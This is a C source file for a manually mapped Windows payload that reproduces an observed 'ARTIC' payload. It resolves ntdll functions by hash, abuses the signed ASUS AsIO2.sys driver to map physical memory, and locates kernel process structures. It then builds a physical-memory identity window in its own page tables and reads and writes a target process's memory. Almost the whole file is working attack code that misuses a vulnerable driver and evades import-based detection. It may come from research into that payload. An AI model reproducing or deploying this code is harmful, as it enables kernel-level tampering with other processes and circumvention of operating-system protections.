/*
 * payload_main.c — ARTIC/ROB RUN replica payload.
 *
 * Manually mapped into the sacrificial host (mpnotify.exe) at the preferred
 * base 0x180000000 by the loader. Not registered in the PEB module list
 * (pathless image, like the recovered ARTIC payload).
 *
 * Reproduces the observed ARTIC payload behavior:
 *   1. Named mutex "Local\IgniteRobRunPhysicalMap" — STATUS_OBJECT_NAME_
 *      COLLISION (183) treated as "already running" (cf. sub_1800551E8).
 *   2. Opens \??\Asusgio2 (the signed ASUS AsIO2.sys device).
 *   3. Bootstraps kernel state with physical reads (temp map cycles):
 *      scans for the System EPROCESS (pool tag 'Proc', pid 4, DTB self-map),
 *      then walks ActiveProcessLinks to find the host (mpnotify.exe) and the
 *      target process. Records target EPROCESS/base/CR3 like the recovered
 *      global record (+0x38 EPROCESS, +0x40 image base, +0x48 CR3).
 *   4. Installs a 1:1 physical-memory identity window into its own page
 *      tables (free PML4 slot <- PML4E 0x17, 256 PDPTEs (j<<30)|0x87 at
 *      physical 0x17000), then reads/writes physical memory with no IOCTL.
 *   5. Reads and writes the target's memory through the engine (CR3 walk +
 *      physical access) and reports everything in the params block.
 *
 * Build: no CRT, no imports — ntdll is located through the host PEB and
 * exports are resolved by FNV-1a name hash (ARTIC style).
 */
#include <stdint.h>
#include <intrin.h>
#include "../../src/common/engine_core.h"
#include "../../src/common/params.h"

typedef unsigned long long u64;
typedef unsigned int u32;
typedef unsigned short u16;
typedef unsigned char u8;
typedef long NTSTATUS;

/* ---- resolved ntdll APIs (dynamic, hash-based like ARTIC) ---- */
typedef struct { u16 len; u16 max; u32 pad; u64 buffer; } UNICODE_STRING64; /* 16 bytes */
typedef struct { u32 Length; u32 pad; u64 RootDirectory; u64 ObjectName;
                 u32 Attributes; u32 pad2; u64 SecurityDescriptor;
                 u64 SecurityQualityOfService; } OBJATTR64; /* 0x30 bytes */
typedef struct { u64 LowPart; long long HighPart; } BIGINT;

typedef void        (*fn_RtlInitUnicodeString)(void* dest, const u16* src);
typedef NTSTATUS    (*fn_NtCreateMutant)(u64* handle, u32 desired, void* attr, int owner);
typedef NTSTATUS    (*fn_NtOpenFile)(u64* handle, u32 access, void* attr, u32* iosb,
                                     u32 share, u32 opts);
typedef NTSTATUS    (*fn_NtDeviceIoControlFile)(u64 handle, void* event, void* apcRoutine,
                                                void* apcCtx, u32* iosb, u32 code,
                                                void* in, u32 inlen, void* out, u32 outlen);
typedef NTSTATUS    (*fn_NtClose)(u64 handle);

static fn_RtlInitUnicodeString  p_RtlInitUnicodeString;
static fn_NtCreateMutant        p_NtCreateMutant;
static fn_NtOpenFile            p_NtOpenFile;
static fn_NtDeviceIoControlFile p_NtDeviceIoControlFile;
static fn_NtClose               p_NtClose;

static u64 g_device;         /* \\.\Asusgio2 handle */
engine_ctx g_ctx;
engine_ops g_ops;
engine_cache g_cache;
u64 g_tgt_cr3;
u64 g_marker_va;
u32 g_marker_size;
u64 g_write_tick;
robrun_params* g_params;
static u64 g_mutex;          /* Local\IgniteRobRunPhysicalMap */
static u32 g_ioctl_pairs;    /* driver map/unmap pairs used */
static volatile robrun_params* g_prm;  /* live breadcrumb target */

/* params block living in the dedicated .params section (loader fills it) */
#pragma section(".params", read, write)
__declspec(allocate(".params"))
volatile robrun_params g_params_block;

/* ---- inline helpers (no CRT) — SSE16 for uncached bulk reads ---- */
#include <emmintrin.h>

static void* mem_set(void* d, int c, u64 n) {
    __stosb((unsigned char*)d, (unsigned char)c, n);
    return d;
}
static void* mem_copy(void* d, const void* s, u64 n) {
    unsigned char* dp = (unsigned char*)d;
    const unsigned char* sp = (const unsigned char*)s;
    while (n >= 64) {
        __m128i a = _mm_loadu_si128((const __m128i*)sp);
        __m128i b = _mm_loadu_si128((const __m128i*)(sp + 16));
        __m128i c = _mm_loadu_si128((const __m128i*)(sp + 32));
        __m128i e = _mm_loadu_si128((const __m128i*)(sp + 48));
        _mm_storeu_si128((__m128i*)dp, a);
        _mm_storeu_si128((__m128i*)(dp + 16), b);
        _mm_storeu_si128((__m128i*)(dp + 32), c);
        _mm_storeu_si128((__m128i*)(dp + 48), e);
        sp += 64; dp += 64; n -= 64;
    }
    while (n--) *dp++ = *sp++;
    return d;
}
static int mem_cmp(const void* a, const void* b, u64 n) {
    const u8* x = (const u8*)a; const u8* y = (const u8*)b;
    while (n--) { if (*x != *y) return (int)*x - (int)*y; x++; y++; }
    return 0;
}

/* FNV-1a over the lowercase export name (ARTIC resolves APIs the same way) */
static u64 fnv1a_lower(const char* name) {
    u64 h = 0xCBF29CE484222325ull;
    while (*name) {
        char c = *name++;
        if (c >= 'A' && c <= 'Z') c += 32;
        h ^= (u8)c;
        h *= 0x100000001B3ull;
    }
    return h;
}

/* ---- PEB walk: locate ntdll ---- */
typedef struct { u64 Flink; u64 Blink; } LE64;

typedef struct _LDR_ENTRY_MIN {
    LE64 InLoadOrderLinks;
    LE64 InMemoryOrderLinks;
    LE64 InInitializationOrderLinks;
    u64  DllBase;
    u64  EntryPoint;
    u32  SizeOfImage;
    u32  pad0;
    u16  FullLen; u16 FullMax; u32 pad1; u64 FullBuffer;
    u16  BaseLen; u16 BaseMax;  u32 pad2; u64 BaseBuffer;
} LDR_ENTRY_MIN;

static u64 find_ntdll_base(void) {
    /* PEB address supplied by the loader (ProcessBasicInformation) — avoids
       any gs-base assumptions for threads created in a suspended process. */
    u64 peb = g_prm ? g_prm->host_peb : 0;
    if (!peb)
        return 0;
    if (g_prm) {
        g_prm->out_status = 0x131;
        g_prm->out_self_cr3 = peb;                /* debug: PEB */
    }
    u64 ldr = *(u64*)(peb + 0x18);
    if (g_prm) {
        g_prm->out_status = 0x132;
        g_prm->out_target_cr3 = ldr;              /* debug: PEB_LDR_DATA */
    }
    LE64* head = (LE64*)(ldr + 0x10); /* PEB_LDR_DATA.InLoadOrderModuleList */
    LE64* cur = (LE64*)head->Flink;
    if (g_prm) {
        g_prm->out_status = 0x133;
        g_prm->out_target_eproc = (u64)cur;       /* debug: first entry */
        g_prm->out_target_base = *(u64*)cur;      /* debug: first Flink */
        if (cur)
            mem_copy((void*)g_prm->out_pattern, (const void*)cur, 64);
    }
    for (int i = 0; i < 24 && cur != head; i++) {
        if (g_prm) {
            LDR_ENTRY_MIN* e = (LDR_ENTRY_MIN*)cur;
            g_prm->out_status = (uint32_t)(0x1000 + i);
            g_prm->out_target_base = e->BaseBuffer;
            g_prm->out_self_cr3 = e->DllBase;
            /* debug: BaseLen/BaseMax/BaseBuffer + the name itself */
            u8* dbg = (u8*)g_prm->out_pattern;
            mem_copy(dbg, (const u8*)cur + 0x58, 16);
            if (e->BaseBuffer && e->BaseLen <= 32)
                mem_copy(dbg + 16, (const void*)e->BaseBuffer, e->BaseLen);
        }
        LDR_ENTRY_MIN* e = (LDR_ENTRY_MIN*)cur;
        const u16* name = (const u16*)e->BaseBuffer;
        u64 len = e->BaseLen / 2;
        if (name && len >= 9) {           /* "ntdll.dll" = 9 chars */
            const u16* p = name + (len - 9);
            if ((p[0] | 0x20) == 'n' && (p[1] | 0x20) == 't' &&
                (p[2] | 0x20) == 'd' && (p[3] | 0x20) == 'l' &&
                (p[4] | 0x20) == 'l' && (p[5] | 0x20) == '.' &&
                (p[6] | 0x20) == 'd' && (p[7] | 0x20) == 'l' &&
                (p[8] | 0x20) == 'l')
                return e->DllBase;
        }
        cur = (LE64*)cur->Flink;
    }
    return 0;
}

/* Export table walk with FNV-1a(lower(name)) matching */
static u64 pe_export_by_hash(u64 image_base, u64 hash) {
    u8* base = (u8*)image_base;
    if (base[0] != 'M' || base[1] != 'Z') return 0;
    u32 e_lfanew = *(u32*)(base + 0x3C);
    u8* nth = base + e_lfanew;
    if (*(u32*)nth != 0x00004550u) return 0;
    u8* opt = nth + 0x18;
    u32 export_rva = *(u32*)(opt + 0x70);
    if (!export_rva) return 0;
    u8* exp = base + export_rva;
    u32 names_count = *(u32*)(exp + 0x18);
    u32* names = (u32*)(base + *(u32*)(exp + 0x20));
    u16* ords  = (u16*)(base + *(u32*)(exp + 0x24));
    u32* funcs = (u32*)(base + *(u32*)(exp + 0x1C));
    for (u32 i = 0; i < names_count; i++) {
        const char* n = (const char*)(base + names[i]);
        if (fnv1a_lower(n) == hash)
            return image_base + funcs[ords[i]];
    }
    return 0;
}

/* ---- engine ops backed by \\.\Asusgio2 ---- */
static int w32_map(void* user, u64 bytes, u64 phys,
                   u64* out_handle, u64* out_view, u64* out_object) {
    (void)user;
    /* ARTIC reuses one 40-byte buffer: size/phys set, rest zero for map */
    u64 req[5];
    req[0] = bytes; req[1] = phys; req[2] = 0; req[3] = 0; req[4] = 0;
    u32 iosb[2];
    u64 t0 = __rdtsc();
    NTSTATUS st = p_NtDeviceIoControlFile(g_device, 0, 0, 0, iosb,
                                          (u32)ASIO2_IOCTL_MAP,
                                          req, 40, req, 40);
    u64 t1 = __rdtsc();
    if (g_prm)
        g_prm->out_pattern[36] = (u8)((t1 - t0) / 2500000ull);  /* map ms debug */
    if (st < 0 || req[2] == 0 || req[3] == 0) {
        if (g_prm)
            g_prm->out_target_base = (u64)(u32)st;  /* last map failure status */
        return ENGINE_ERR_MAP;
    }
    *out_handle = req[2];
    *out_view   = req[3];
    *out_object = req[4];
    g_ioctl_pairs++;
    return ENGINE_OK;
}

static int w32_unmap(void* user, u64 handle, u64 view, u64 object) {
    (void)user;
    /* the unmap request carries the full previous buffer (observed) */
    u64 req[5];
    req[0] = 0; req[1] = 0;
    req[2] = handle; req[3] = view; req[4] = object;
    u32 iosb[2];
    (void)p_NtDeviceIoControlFile(g_device, 0, 0, 0, iosb,
                                  (u32)ASIO2_IOCTL_UNMAP,
                                  req, 40, req, 40);
    return ENGINE_OK;
}

static int w32_view_copy(void* user, u64 view_va, u64 view_offset,
                         void* buf, u64 len, int write) {
    (void)user;
    void* dst = (void*)(view_va + view_offset);
    if (write) mem_copy(dst, buf, len);
    else       mem_copy(buf, dst, len);
    return ENGINE_OK;
}

/* ---- CRC32 (read verification) ---- */
static u32 crc32_buf(const u8* p, u32 n) {
    u32 c = 0xFFFFFFFFu;
    for (u32 i = 0; i < n; i++) {
        c ^= p[i];
        for (int k = 0; k < 8; k++)
            c = (c >> 1) ^ (0xEDB88320u & (0u - (c & 1)));
    }
    return c ^ 0xFFFFFFFFu;
}

/* ---- kernel bootstrap (build-independent) ----
   1. find a kernel-capable CR3 via the PML4 self-map (fixed index 0x1ED)
   2. read PsInitialSystemProcess (kernel base + RVA from the loader)
   3. derive the EPROCESS layout from the System object itself:
      DTB offset (self-mapping qword), name offset ("System"), links offset
      (neighbor must be a different process with a self-mapped DTB),
      pid offset (u32 4 below the links offset)
   4. walk ActiveProcessLinks for the host (pid) and the target (name) */

static u64 g_sys_eproc;
static u64 g_ram_upper;
static volatile robrun_params* g_prm;

static u32 g_off_dtb = 0, g_off_pid = 0, g_off_links = 0, g_off_name = 0,
           g_off_base = 0;
static u64 g_sys_cr3;

static int pml4_selfmap_ok(engine_ctx* ctx, engine_ops* ops, u64 page) {
    /* Windows keeps the PML4 self-map at fixed index 0x1ED */
    u64 entry = 0;
    if (engine_phys_copy(ctx, ops, (page & ROBRUN_PAGE_MASK) + 8 * 0x1ED,
                         &entry, 8, 0) != ENGINE_OK)
        return 0;
    return (entry & ROBRUN_PAGE_MASK) == (page & ROBRUN_PAGE_MASK) && (entry & 1);
}

/* scan the RAM ranges for a PML4 page whose self-map entry points at itself
   AND that can translate the kernel base (MZ check) — i.e. a kernel CR3 */
static u64 find_kernel_cr3(engine_ctx* ctx, engine_ops* ops, u64 nt_base) {
    #define SCAN_SPAN 0x100000ull
    #define SCAN_MAX_RANGES 64
    static u8 span[SCAN_SPAN];
    u64 bases[SCAN_MAX_RANGES], sizes[SCAN_MAX_RANGES];
    int n = 0;
    if (g_prm && g_prm->ram_range_count > 0) {
        n = (int)g_prm->ram_range_count;
        if (n > SCAN_MAX_RANGES) n = SCAN_MAX_RANGES;
        for (int i = 0; i < n; i++) {
            bases[i] = g_prm->ram_ranges[i].base;
            sizes[i] = g_prm->ram_ranges[i].size;
        }
    } else {
        /* fallback: classic desktop layout — scan below the 32-bit PCI
           MMIO window and above 4 GiB, skipping the hole entirely
           (crossing it through \Device\PhysicalMemory hangs the box) */
        uint64_t top = g_ram_upper;
        bases[0] = 0x100000;
        uint64_t low_top = top < 0xA0000000ull ? top : 0xA0000000ull;
        sizes[0] = (low_top > 0x100000) ? (low_top - 0x100000) : 0;
        n = 1;
        if (top > 0x100000000ull) {
            bases[n] = 0x100000000ull;
            sizes[n] = top - 0x100000000ull;
            n++;
        }
    }
    u32 candidates = 0;
    u64 first_page = 0, first_entry = 0, first_walk = 0;
    for (int r = 0; r < n; r++) {
        u64 range_end = bases[r] + sizes[r];
        for (u64 pa = bases[r]; pa + 0x1000 <= range_end; ) {
            u64 cur = range_end - pa;
            if (cur > SCAN_SPAN) cur = SCAN_SPAN;
            if (engine_phys_copy(ctx, ops, pa, span, cur, 0) != ENGINE_OK) {
                pa += cur;
                continue;
            }
            for (u64 off = 0; off + 0x1000 <= cur; off += 0x1000) {
                const u8* page = span + off;
                u64 entry = 0;
                int is_pml4 = 0;
                for (unsigned k = 0; k < 512; k++) {
                    u64 e;
                    mem_copy(&e, page + 8 * k, 8);
                    if ((e & ROBRUN_PAGE_MASK) == (pa + off) && (e & 1)) {
                        entry = e;
                        is_pml4 = 1;
                        break;
                    }
                }
                if (!is_pml4)
                    continue;
                if (!pml4_selfmap_ok(ctx, ops, pa + off))
                    continue;
                candidates++;
                if (candidates == 1) {
                    first_page = pa + off;
                    first_entry = entry;
                    u64 pa2 = 0;
                    if (engine_walk(ctx, ops, pa + off, nt_base, &pa2) == ENGINE_OK)
                        first_walk = pa2;
                    if (g_prm) {
                        mem_copy((void*)g_prm->out_pattern, &first_page, 8);
                        mem_copy((u8*)g_prm->out_pattern + 8, &first_entry, 8);
                        mem_copy((u8*)g_prm->out_pattern + 16, &first_walk, 8);
                    }
                }
                /* must translate the kernel base and see an MZ image */
                u64 pa2 = 0;
                if (engine_walk(ctx, ops, pa + off, nt_base, &pa2) != ENGINE_OK ||
                    pa2 == 0)
                    continue;
                u8 mz[2] = {0, 0};
                if (engine_phys_copy(ctx, ops, pa2, mz, 2, 0) != ENGINE_OK)
                    continue;
                if (mz[0] == 'M' && mz[1] == 'Z') {
                    if (g_prm)
                        g_prm->out_read_crc = candidates;
                    return pa + off;
                }
            }
            if (g_prm)
                g_prm->out_ioctl_pairs = (u32)((pa >> 12) & 0xFFFFFFFFu);
            pa += cur;
        }
    }
    if (g_prm)
        g_prm->out_read_crc = candidates;
    return 0;
    #undef SCAN_SPAN
    #undef SCAN_MAX_RANGES
}

/* translate + read a kernel VA through a CR3 using the engine walker */
static int read_kernel_va(engine_ctx* ctx, engine_ops* ops, u64 cr3,
                          u64 va, void* buf, u64 len) {
    u8* p = (u8*)buf;
    while (len) {
        u64 pa = 0;
        if (engine_walk(ctx, ops, cr3, va, &pa) != ENGINE_OK || pa == 0)
            return 0;
        u64 in_page = va & 0xFFF;
        u64 chunk = 0x1000 - in_page;
        if (chunk > len) chunk = len;
        if (engine_phys_copy(ctx, ops, pa, p, chunk, 0) != ENGINE_OK)
            return 0;
        p += chunk; va += chunk; len -= chunk;
    }
    return 1;
}

static int is_kernel_va(u64 v) {
    return (v >> 48) == 0xFFFFull;
}

/* derive EPROCESS field offsets from the System object (0x800 bytes) */
static int derive_eprocess_layout(engine_ctx* ctx, engine_ops* ops,
                                  u64 sys_va, u8* ebuf) {
    if (!read_kernel_va(ctx, ops, g_sys_cr3, sys_va, ebuf, 0x800))
        return 0;
    if (g_prm)
        mem_copy((void*)g_prm->out_pattern, ebuf, 64);  /* debug peek */

    /* DTB offset: first self-mapping, page-aligned pointer below 0x100 */
    for (u32 off = 0; off + 8 <= 0x100; off += 8) {
        u64 v;
        mem_copy(&v, ebuf + off, 8);
        if (v == 0 || (v & 0xFFF) != 0 || (v >> 52) != 0)
            continue;
        if (pml4_selfmap_ok(ctx, ops, v & ROBRUN_PAGE_MASK)) {
            g_off_dtb = off;
            g_sys_cr3 = v & ROBRUN_PAGE_MASK;
            break;
        }
    }
    if (g_off_dtb == 0)
        return 0;

    /* name offset: ASCII "System\0" */
    for (u32 off = 0; off + 7 < 0x800; off++) {
        if (ebuf[off] == 'S' && ebuf[off+1] == 'y' && ebuf[off+2] == 's' &&
            ebuf[off+3] == 't' && ebuf[off+4] == 'e' && ebuf[off+5] == 'm' &&
            ebuf[off+6] == 0) {
            g_off_name = off;
            break;
        }
    }
    if (g_off_name == 0)
        return 0;

    /* links offset: a kernel-VA qword whose neighbor is a different
       process with a self-mapped DTB */
    for (u32 off = 0x40; off + 16 <= 0x800; off += 8) {
        u64 flink, blink;
        mem_copy(&flink, ebuf + off, 8);
        mem_copy(&blink, ebuf + off + 8, 8);
        if (!is_kernel_va(flink) || !is_kernel_va(blink))
            continue;
        u64 next = flink - off;
        if (next == sys_va)
            continue;
        u64 ndtb = 0;
        if (!read_kernel_va(ctx, ops, g_sys_cr3, next + g_off_dtb, &ndtb, 8))
            continue;
        if (ndtb == 0 || (ndtb & 0xFFF) != 0 || (ndtb >> 52) != 0)
            continue;
        if (!pml4_selfmap_ok(ctx, ops, ndtb & ROBRUN_PAGE_MASK))
            continue;
        u8 nname[16];
        if (!read_kernel_va(ctx, ops, g_sys_cr3, next + g_off_name, nname, 16))
            continue;
        if (mem_cmp(nname, "System", 7) == 0)
            continue;
        g_off_links = off;
        break;
    }
    if (g_off_links == 0)
        return 0;

    /* pid offset: u32 == 4 closest below the links offset */
    for (int off = (int)g_off_links - 4; off >= 0; off -= 4) {
        u32 pid;
        mem_copy(&pid, ebuf + off, 4);
        if (pid == 4) {
            g_off_pid = (u32)off;
            break;
        }
    }
    if (g_off_pid == 0)
        return 0;

    if (g_prm) {
        g_prm->out_target_base = ((u64)g_off_dtb << 32) |
                                 ((u64)g_off_pid << 16) |
                                 ((u64)g_off_links << 8) | (u64)g_off_name;
    }
    return 1;
}

/* walk ActiveProcessLinks from System; fills eproc/dtb/base on match */
static int find_process_by_pid(engine_ctx* ctx, engine_ops* ops,
                               u32 pid_want, u64* out_eproc, u64* out_dtb,
                               u64* out_base) {
    u64 cur = g_sys_eproc;
    for (int i = 0; i < 4096; i++) {
        u64 flink = 0;
        if (!read_kernel_va(ctx, ops, g_sys_cr3, cur + g_off_links, &flink, 8))
            return 0;
        if (!is_kernel_va(flink))
            return 0;
        u64 eproc = flink - g_off_links;
        if (eproc == g_sys_eproc)
            break;
        u32 pid = 0;
        u64 dtb = 0, base = 0;
        if (read_kernel_va(ctx, ops, g_sys_cr3, eproc + g_off_pid, &pid, 4) &&
            pid == pid_want) {
            if (read_kernel_va(ctx, ops, g_sys_cr3, eproc + g_off_dtb, &dtb, 8) &&
                dtb && (dtb >> 52) == 0 &&
                read_kernel_va(ctx, ops, g_sys_cr3, eproc + g_off_base, &base, 8)) {
                if (out_eproc) *out_eproc = eproc;
                if (out_dtb)   *out_dtb = dtb & ROBRUN_PAGE_MASK;
                if (out_base)  *out_base = base;
                return 1;
            }
        }
        cur = eproc;
    }
    return 0;
}

static int find_process_by_name(engine_ctx* ctx, engine_ops* ops,
                                const wchar_t* wname, u64* out_eproc,
                                u64* out_dtb, u64* out_base) {
    char name[32];
    u64 name_len = 0;
    for (; wname[name_len] && name_len < 31; name_len++)
        name[name_len] = (char)wname[name_len];
    name[name_len] = 0;

    u64 cur = g_sys_eproc;
    for (int i = 0; i < 4096; i++) {
        u64 flink = 0;
        if (!read_kernel_va(ctx, ops, g_sys_cr3, cur + g_off_links, &flink, 8))
            return 0;
        if (!is_kernel_va(flink))
            return 0;
        u64 eproc = flink - g_off_links;
        if (eproc == g_sys_eproc)
            break;
        u8 namebuf[16];
        u64 dtb = 0, base = 0;
        if (read_kernel_va(ctx, ops, g_sys_cr3, eproc + g_off_name,
                           namebuf, 16)) {
            int ok = 1;
            for (u64 c = 0; c <= name_len; c++) {
                char got = (c < 15) ? (char)namebuf[c] : 0;
                char want = (c < name_len) ? name[c] : 0;
                if (got != want) { ok = 0; break; }
            }
            if (ok &&
                read_kernel_va(ctx, ops, g_sys_cr3, eproc + g_off_dtb, &dtb, 8) &&
                dtb && (dtb >> 52) == 0 &&
                read_kernel_va(ctx, ops, g_sys_cr3, eproc + g_off_base, &base, 8)) {
                if (out_eproc) *out_eproc = eproc;
                if (out_dtb)   *out_dtb = dtb & ROBRUN_PAGE_MASK;
                if (out_base)  *out_base = base;
                return 1;
            }
        }
        cur = eproc;
    }
    return 0;
}

/* derive the SectionBaseAddress offset for a found process by validating
   user-VA candidates against its own page tables (MZ at the image base) */
static u64 derive_base_offset(engine_ctx* ctx, engine_ops* ops,
                              u64 eproc, u64 cr3) {
    static u8 buf[0x800];
    if (!read_kernel_va(ctx, ops, cr3, eproc, buf, 0x800))
        return 0;
    for (u32 off = 0; off + 8 <= 0x800; off += 8) {
        u64 v;
        mem_copy(&v, buf + off, 8);
        if (v < 0x7FF000000000ull || v >= 0x800000000000ull)
            continue;
        u64 pa = 0;
        if (engine_walk(ctx, ops, cr3, v, &pa) != ENGINE_OK || pa == 0)
            continue;
        u8 mz[2] = {0, 0};
        if (engine_phys_copy(ctx, ops, pa, mz, 2, 0) != ENGINE_OK)
            continue;
        if (mz[0] == 'M' && mz[1] == 'Z') {
            g_off_base = off;
            return v;
        }
    }
    return 0;
}

/* ---- init ---- */
static void payload_fail(robrun_params* prm, u32 status) {
    if (prm) {
        prm->out_status = status;
        prm->out_done = 1;
    }
}

static void payload_body(robrun_params* prm) {
    u8 pattern[64];
    u8 written[64];

    prm->out_status = ROBRUN_STATUS_INIT;
    g_ram_upper = prm->ram_upper;
    g_prm = prm;
    if (prm->host_peb == 0) { payload_fail(prm, ROBRUN_STATUS_NO_DEVICE); return; }

    /* 1. resolve ntdll exports by hash */
    u64 ntdll = find_ntdll_base();
    prm->out_status = 103;                 /* ntdll lookup done */
    if (!ntdll) { payload_fail(prm, ROBRUN_STATUS_NO_DEVICE); return; }
    p_RtlInitUnicodeString  = (fn_RtlInitUnicodeString)pe_export_by_hash(ntdll, fnv1a_lower("RtlInitUnicodeString"));
    p_NtCreateMutant        = (fn_NtCreateMutant)pe_export_by_hash(ntdll, fnv1a_lower("NtCreateMutant"));
    p_NtOpenFile            = (fn_NtOpenFile)pe_export_by_hash(ntdll, fnv1a_lower("NtOpenFile"));
    p_NtDeviceIoControlFile = (fn_NtDeviceIoControlFile)pe_export_by_hash(ntdll, fnv1a_lower("NtDeviceIoControlFile"));
    p_NtClose               = (fn_NtClose)pe_export_by_hash(ntdll, fnv1a_lower("NtClose"));
    if (g_prm) {  /* debug: resolved pointers (low dwords) */
        u8* dbg = (u8*)g_prm->out_pattern;
        mem_set(dbg, 0, 40);
        u32 v;
        v = (u32)p_RtlInitUnicodeString;      mem_copy(dbg + 0,  &v, 4);
        v = (u32)p_NtCreateMutant;            mem_copy(dbg + 4,  &v, 4);
        v = (u32)p_NtOpenFile;                mem_copy(dbg + 8,  &v, 4);
        v = (u32)p_NtDeviceIoControlFile;     mem_copy(dbg + 12, &v, 4);
        v = (u32)p_NtClose;                   mem_copy(dbg + 16, &v, 4);
        v = (u32)ntdll;                       mem_copy(dbg + 20, &v, 4);
    }
    if (!p_RtlInitUnicodeString || !p_NtCreateMutant || !p_NtOpenFile ||
        !p_NtDeviceIoControlFile || !p_NtClose) {
        payload_fail(prm, ROBRUN_STATUS_NO_DEVICE);
        return;
    }
    prm->out_status = 109;

    /* 2. single-instance mutex "Local\IgniteRobRunPhysicalMap" */
    {
        static const u16 mutex_nt[] = {
            '\\','B','a','s','e','N','a','m','e','d','O','b','j','e','c','t','s','\\',
            'L','o','c','a','l','\\','I','g','n','i','t','e','R','o','b','R','u','n',
            'P','h','y','s','i','c','a','l','M','a','p', 0
        };
        UNICODE_STRING64 un;
        un.pad = 0;
        p_RtlInitUnicodeString(&un, mutex_nt);
        OBJATTR64 oa;
        mem_set(&oa, 0, sizeof(oa));
        oa.Length = 0x30;
        oa.Attributes = 0x40; /* OBJ_CASE_INSENSITIVE */
        oa.ObjectName = (u64)&un;
        u64 mutant = 0;
        NTSTATUS st = p_NtCreateMutant(&mutant, 0x1F0001u /* MUTANT_ALL_ACCESS */, &oa, 0);
        if (st == (NTSTATUS)0xC0000035u /* STATUS_OBJECT_NAME_COLLISION == 183 */) {
            if (mutant) p_NtClose(mutant);
            payload_fail(prm, ROBRUN_STATUS_NO_MUTEX);
            return;
        }
        if (st < 0 || mutant == 0) { payload_fail(prm, ROBRUN_STATUS_NO_MUTEX); return; }
        g_mutex = mutant;
    }
    prm->out_status = 110;

    /* 3. open \??\Asusgio2 (captured: GENERIC_READ|WRITE|SYNCHRONIZE) */
    {
        static const u16 dev[] = { '\\','?','?','\\','A','s','u','s','g','i','o','2', 0 };
        UNICODE_STRING64 un;
        mem_set(&un, 0, sizeof(un));
        p_RtlInitUnicodeString(&un, dev);
        OBJATTR64 oa;
        mem_set(&oa, 0, sizeof(oa));
        oa.Length = 0x30;
        oa.Attributes = 0x40;
        oa.ObjectName = (u64)&un;
        u32 iosb[2];
        u64 handle = 0;
        NTSTATUS st = p_NtOpenFile(&handle,
                                   0x0012019Fu /* FILE_GENERIC_READ|WRITE */,
                                   &oa, iosb,
                                   0x3 /* FILE_SHARE_READ|WRITE */,
                                   0x60 /* SYNCHRONOUS_IO_NONALERT|NON_DIRECTORY */);
        if (st < 0 || handle == 0) {
            prm->out_read_crc = (u32)st;   /* exact failure status */
            payload_fail(prm, ROBRUN_STATUS_NO_DEVICE);
            return;
        }
        g_device = handle;
    }
    prm->out_status = 120;

    /* 4. engine context + kernel bootstrap (build-independent) */
    engine_ctx_init(&g_ctx);
    g_ops.user = 0;
    g_ops.map = w32_map;
    g_ops.unmap = w32_unmap;
    g_ops.view_copy = w32_view_copy;
    g_ctx.device = g_device;
    g_ctx.phys_upper = g_ram_upper;

    if (prm->nt_base == 0 || prm->psi_rva == 0) {
        payload_fail(prm, ROBRUN_STATUS_NO_SELF);
        return;
    }
    u64 cr3_0 = find_kernel_cr3(&g_ctx, &g_ops, prm->nt_base);
    if (!cr3_0) { payload_fail(prm, ROBRUN_STATUS_NO_SELF); return; }
    g_sys_cr3 = cr3_0;
    prm->out_status = 130;

    u64 sys_eproc_va = 0;
    if (!read_kernel_va(&g_ctx, &g_ops, cr3_0, prm->nt_base + prm->psi_rva,
                        &sys_eproc_va, 8) || !is_kernel_va(sys_eproc_va)) {
        payload_fail(prm, ROBRUN_STATUS_NO_SELF);
        return;
    }
    g_sys_eproc = sys_eproc_va;
    prm->out_status = 131;

    static u8 ebuf[0x800];
    if (!derive_eprocess_layout(&g_ctx, &g_ops, sys_eproc_va, ebuf)) {
        payload_fail(prm, ROBRUN_STATUS_NO_SELF);
        return;
    }
    prm->out_status = 140;

    /* 5. find host by pid (name is ambiguous: other mpnotify instances may
       exist) and the target by name via the process list */
    u64 self_dtb = 0, self_eproc = 0, self_base = 0;
    u64 tgt_dtb = 0, tgt_eproc = 0, tgt_base = 0;
    if (prm->host_pid == 0 ||
        !find_process_by_pid(&g_ctx, &g_ops, prm->host_pid,
                             &self_eproc, &self_dtb, &self_base)) {
        payload_fail(prm, ROBRUN_STATUS_NO_SELF);
        return;
    }
    prm->out_status = 150;
    if (!find_process_by_name(&g_ctx, &g_ops, prm->target_name,
                              &tgt_eproc, &tgt_dtb, &tgt_base)) {
        payload_fail(prm, ROBRUN_STATUS_NO_TARGET);
        return;
    }
    prm->out_status = 151;
    tgt_base = derive_base_offset(&g_ctx, &g_ops, tgt_eproc, tgt_dtb);
    g_tgt_cr3 = tgt_dtb;
    g_marker_va = prm->marker_va;
    g_marker_size = prm->marker_size;
    g_write_tick = prm->write_tick;
    g_params = prm;
    prm->out_self_cr3 = self_dtb;
    prm->out_target_cr3 = tgt_dtb;
    prm->out_target_eproc = tgt_eproc;
    prm->out_target_base = tgt_base;

    /* 6. identity map into our own page tables (cf. init routine) */
    g_ctx.pml4_base2 = self_dtb;
    if (engine_setup_identity_map(&g_ctx, &g_ops, self_dtb) != ENGINE_OK) {
        payload_fail(prm, ROBRUN_STATUS_NO_IDENTITY);
        return;
    }
    prm->out_identity_va = g_ctx.identity_va;
    prm->out_status = 160;

    /* 7. read the planted pattern from the target */
    engine_cache_init(&g_cache);
    g_cache.cr3 = tgt_dtb;
    g_cache.generation = g_ctx.generation;

    mem_set(pattern, 0, sizeof(pattern));
    if (engine_mem_access(&g_ctx, &g_ops, &g_cache, tgt_dtb, prm->marker_va,
                          pattern, prm->marker_size, 0) != ENGINE_OK) {
        payload_fail(prm, ROBRUN_STATUS_READ_FAIL);
        return;
    }
    mem_copy(prm->out_pattern, pattern, 64);
    prm->out_read_crc = crc32_buf(pattern, prm->marker_size);
    prm->out_status = 170;

    /* 8. write demo: tick repeated across the marker buffer */
    if (prm->flags & 1) {
        mem_set(written, 0, sizeof(written));
        for (u32 i = 0; i < prm->marker_size && i < 64; i += 8)
            mem_copy(written + i, &prm->write_tick, 8);
        if (engine_mem_access(&g_ctx, &g_ops, &g_cache, tgt_dtb, prm->marker_va,
                              written, prm->marker_size, 1) != ENGINE_OK) {
            payload_fail(prm, ROBRUN_STATUS_WRITE_FAIL);
            return;
        }
        mem_copy(prm->out_written, written, 64);
    }

    prm->out_ioctl_pairs = g_ioctl_pairs;
    prm->out_status = ROBRUN_STATUS_OK;
    prm->out_done = 1;
    gui_start(pe_export_by_hash, fnv1a_lower);   /* menu thread keeps the host alive */
}

int rr_read(u64 cr3, u64 va, void* buf, u64 len) {
    return engine_mem_access(&g_ctx, &g_ops, &g_cache, cr3, va, buf, len, 0);
}
